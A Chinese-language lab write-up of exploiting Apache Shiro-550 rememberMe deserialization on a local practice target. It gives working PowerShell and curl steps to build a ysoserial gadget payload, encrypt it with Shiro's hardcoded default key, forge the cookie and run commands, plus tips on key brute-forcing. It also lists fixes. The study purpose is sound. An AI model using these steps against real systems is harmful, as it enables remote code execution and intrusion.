# Shiro-550 rememberMe 反序列化 RCE — 自建靶场实战

!!! info "环境信息"

    靶场：自建 VulnerableShiro（用真实 shiro-core-1.2.4 类库复刻 rememberMe 逻辑）
    地址：`http://127.0.0.1:8080`
    工具：ysoserial v0.0.6、curl、PowerShell 5.1
    目标：伪造 rememberMe Cookie 触发反序列化，实现远程命令执行（RCE）

---

## 一、漏洞原理

Apache Shiro 是 Java 生态最常用的安全框架（认证 / 授权 / 会话 / 加密），国内大量系统基于它：若依（RuoYi）、各种 OA、管理后台。

它的「记住我」功能是这样工作的：

```
登录时勾选"记住我"
  → 把用户身份对象（Principal）序列化
  → AES-CBC 加密（随机 IV 前置 16 字节）
  → Base64 编码
  → 写入 rememberMe Cookie

下次访问时反过来：
  Base64 解码 → AES 解密 → 反序列化恢复身份
```

问题出在两个设计缺陷的**叠加**：

| # | 缺陷 | 后果 |
|---|---|---|
| 1 | **AES 密钥是硬编码默认值** `kPH+bIxk5D2deZiIxcaaaA==`，开发者常常不改 | 攻击者可以自行「加密」出服务端认得的 Cookie（伪造凭证的前提） |
| 2 | **解密后直接反序列化，没有任何类型校验** | 攻击者可以把恶意序列化对象图塞进去（RCE 的前提） |

Cookie 格式：`rememberMe = Base64( 16字节随机IV + AES-CBC密文(序列化数据) )`。

**指纹识别原理**：Shiro 解不开任何一个 rememberMe 值（乱写、密钥不对、序列化损坏），都会固定下发 `Set-Cookie: rememberMe=deleteMe` 让浏览器删掉无效 Cookie。这个行为高度固定，成了扫描器识别 Shiro 的标准手法。

**利用链原理（Gadget）**：恶意 payload 不是 shellcode，而是一串互相引用的「陷阱对象」——以 CommonsCollections6 链为例：

```
HashSet.readObject()
  → TiedMapEntry.hashCode()      // 重建集合时被自动调用
  → LazyMap.get()                // 装饰器模式被滥用
  → ChainedTransformer.transform()
  → Runtime.exec(恶意命令)        // 终点
```

每个类都是正常类，恶意只藏在**对象之间的引用关系**里：反序列化「还原数据」这个正常动作会沿着链条一路调用到 `Runtime.exec`。

---

## 二、利用过程

### 第 1 步：指纹识别

```powershell
curl.exe -s -i http://127.0.0.1:8080/ -H "Cookie: rememberMe=1"
```

响应：

```http
HTTP/1.1 200 OK
Set-cookie: rememberMe=deleteMe; Path=/

Hello, anonymous guest (rememberMe 无效)
```

看到 `rememberMe=deleteMe` 即确认 Shiro；响应体说明服务端确实在解析 rememberMe（存在反序列化入口）。

### 第 2 步：生成恶意序列化对象

用 ysoserial 的 CommonsCollections6 链，命令为写入一个证据文件：

```powershell
cd E:\文件\Trae-CN\temp_20261123_01\shiro-lab
Start-Process java -ArgumentList '--add-opens','java.base/java.util=ALL-UNNAMED','-jar','ysoserial-all.jar','CommonsCollections6','"powershell -c Set-Content C:\Users\ZhuanZ\AppData\Local\Temp\shiro_pwned.txt shiro-rce-ok"' -RedirectStandardOutput payload.bin -NoNewWindow -Wait
```

两个实测细节：

- JDK 21 下 ysoserial 必须加 `--add-opens java.base/java.util=ALL-UNNAMED`，否则反射 `HashSet.map` 报 `InaccessibleObjectException`
- 不要用 PowerShell 的 `>` 重定向（会给二进制文件加 BOM 头，导致解密端报 `invalid stream header`），用 `Start-Process -RedirectStandardOutput`
- 命令参数含空格时 `-ArgumentList` 元素要加内嵌引号（`'"..."'`），否则被拆成多个参数

验证文件头是 Java 序列化魔数 `ac ed 00 05`：

```powershell
([IO.File]::ReadAllBytes("payload.bin"))[0..3] -join ','
# 输出: 172,237,0,5
```

### 第 3 步：AES-CBC 加密 + Base64 伪造 Cookie

```powershell
$key = [Convert]::FromBase64String("kPH+bIxk5D2deZiIxcaaaA==")   # Shiro 硬编码默认密钥
$data = [IO.File]::ReadAllBytes("E:\文件\Trae-CN\temp_20261123_01\shiro-lab\payload.bin")
$aes = [Security.Cryptography.Aes]::Create()
$aes.Key = $key; $aes.Mode = "CBC"; $aes.Padding = "PKCS7"
$enc = $aes.CreateEncryptor().TransformFinalBlock($data, 0, $data.Length)
$cookie = [Convert]::ToBase64String($aes.IV + $enc)   # IV 前置 16 字节
```

### 第 4 步：发送 payload，触发 RCE

```powershell
curl.exe -s -i http://127.0.0.1:8080/ -H "Cookie: rememberMe=$cookie"
```

判定成功的三个证据：

```text
1. 响应头里没有 deleteMe（解密+反序列化都成功了）
2. 响应体: Hello, [foo=1] (rememberMe 校验通过)
3. Get-Content C:\Users\ZhuanZ\AppData\Local\Temp\shiro_pwned.txt
   输出: shiro-rce-ok          ← 命令真的执行了
```

实测（完整攻击链验证）：

```text
Set-cookie: rememberMe=deleteMe                    ← 指纹 ✓
Hello, [foo=1] (rememberMe 校验通过)               ← payload 触发 ✓
shiro-rce-ok                                       ← RCE 证据 ✓
```

### 延伸实验

| 实验 | 做法 | 预期 |
|---|---|---|
| 换命令 | ysoserial 命令改成写另一个文件 | 命令可控 |
| 错误密钥 | Step 3 把 key 换成任意错值 | Step 4 又回 deleteMe——这正是 key 爆破的判定依据 |
| 换利用链 | `CommonsCollections6` → `CommonsBeanutils1` | 靶场 classpath 有 beanutils，同样打通 |
| 正常用户对照 | `curl -i "http://127.0.0.1:8080/login?user=admin"` | 观察服务端如何下发合法 rememberMe |

---

## 三、为什么能成功

1. **密钥可得**：默认密钥写死在 shiro-core 源码里（`Base64.decode("kPH+bIxk5D2deZiIxcaaaA==")`），等于公开。现实中用常见密钥字典爆破——判定依据就是「发过去不再回 deleteMe 的那个 key」。
2. **反序列化无校验**：`DefaultSerializer.deserialize` 直接 `ObjectInputStream.readObject()`，没有类型白名单，恶意对象图畅通无阻。
3. **利用链现成**：目标 classpath 上的 commons-collections / commons-beanutils 提供了「中间环」（`InvokerTransformer` 可任意反射调用、`LazyMap` 可触发 factory），ysoserial 把链组装好直接用。

一句话：**加密算法是公开的（Kerckhoffs 原则），秘密本应只有密钥；而密钥写死在源码里变成了公开信息，再加上反序列化不设防，两者叠加成 RCE。**

---

## 四、深坑实录：SHIRO-767 数组类名 bug（面试加分项）

真实 shiro-core **1.2.4** 上直接扔 ysoserial payload 会失败：

```text
java.lang.ClassNotFoundException: [Lorg.apache.commons.collections.Transformer;
  或 java.io.StreamCorruptedException: invalid type code: CA
```

根因（SHIRO-767）：Shiro 1.2.4 的 `ClassResolvingObjectInputStream` 用 `ClassUtils.forName` → `ClassLoader.loadClass()` 解析类名，而 **`ClassLoader.loadClass()` 不支持数组类名**（`[B`、`[L...;`）。ysoserial 的链几乎都含数组字段（CC6 的 `iTransformers`、TemplatesImpl 的 `_bytecodes`），反序列化到数组字段就崩。

实验证实：

```java
cl.loadClass("[B");                      // ✗ ClassNotFoundException
Class.forName("[B", false, cl);          // ✓ 成功
```

官方直到 **1.10** 才修复（`Class.forName` 替换 `cl.loadClass()`）。真实 1.2.4 的打法：

- 无数组利用链 + JRMPClient 二次反序列化
- 或使用内置适配链的专用工具（如 ShiroExploit）

本靶场在 `FixedSerializer`（覆写 `resolveClass` 为 `Class.forName`）中打了官方同款补丁，保证标准 ysoserial 链可用。这也解释了「为什么网上有些 payload 在真实 1.2.4 上打不通」。

---

## 五、修复建议

1. **更换 rememberMe 密钥**为随机强密钥（首要；Shiro 1.4.2+ 默认随机生成）
2. **升级 Shiro** ≥ 1.2.5（修 550）/ ≥ 1.4.2（修 721）/ 最新 1.13+
3. 临时缓解：关闭 rememberMe 功能；WAF 拦截含序列化特征（`rO0AB`、`AC ED 00 05`）的 rememberMe 值
4. 两个缺陷要**配套修**：只换密钥挡不住 721（不需要密钥），只升级不换密钥仍有伪造身份风险

---

## 五·补、常见追问（2026-12-03 补）

**Q：`rememberMe=deleteMe` 是什么意思？**
不是提示语，是 Shiro **故意把 Cookie 值设成 `deleteMe` 并加过期时间**，让浏览器删掉无效的 rememberMe——任何解不开的值（乱写、密钥不对、序列化损坏）都会触发，行为高度固定，所以成了指纹。

**Q：deleteMe 怎么反过来用于攻击？**
key 爆破的判定依据：用字典里的 key 加密一个合法序列化对象挨个发，**哪个 key 发过去不再回 deleteMe**，哪个就是正确密钥。错的 key 只会换来 deleteMe，无害。

**Q：恶意序列化对象到底是什么？**
一组互相引用的"陷阱对象"组成的字节流（利用链 Gadget），详见 [反序列化利用链入门](java-gadget.md)。

## 参考

- Apache SHIRO-550 / CVE-2016-4437
- ysoserial: <https://github.com/frohoff/ysoserial>
- SHIRO-767: ClassResolvingObjectInputStream cannot resolve array class names
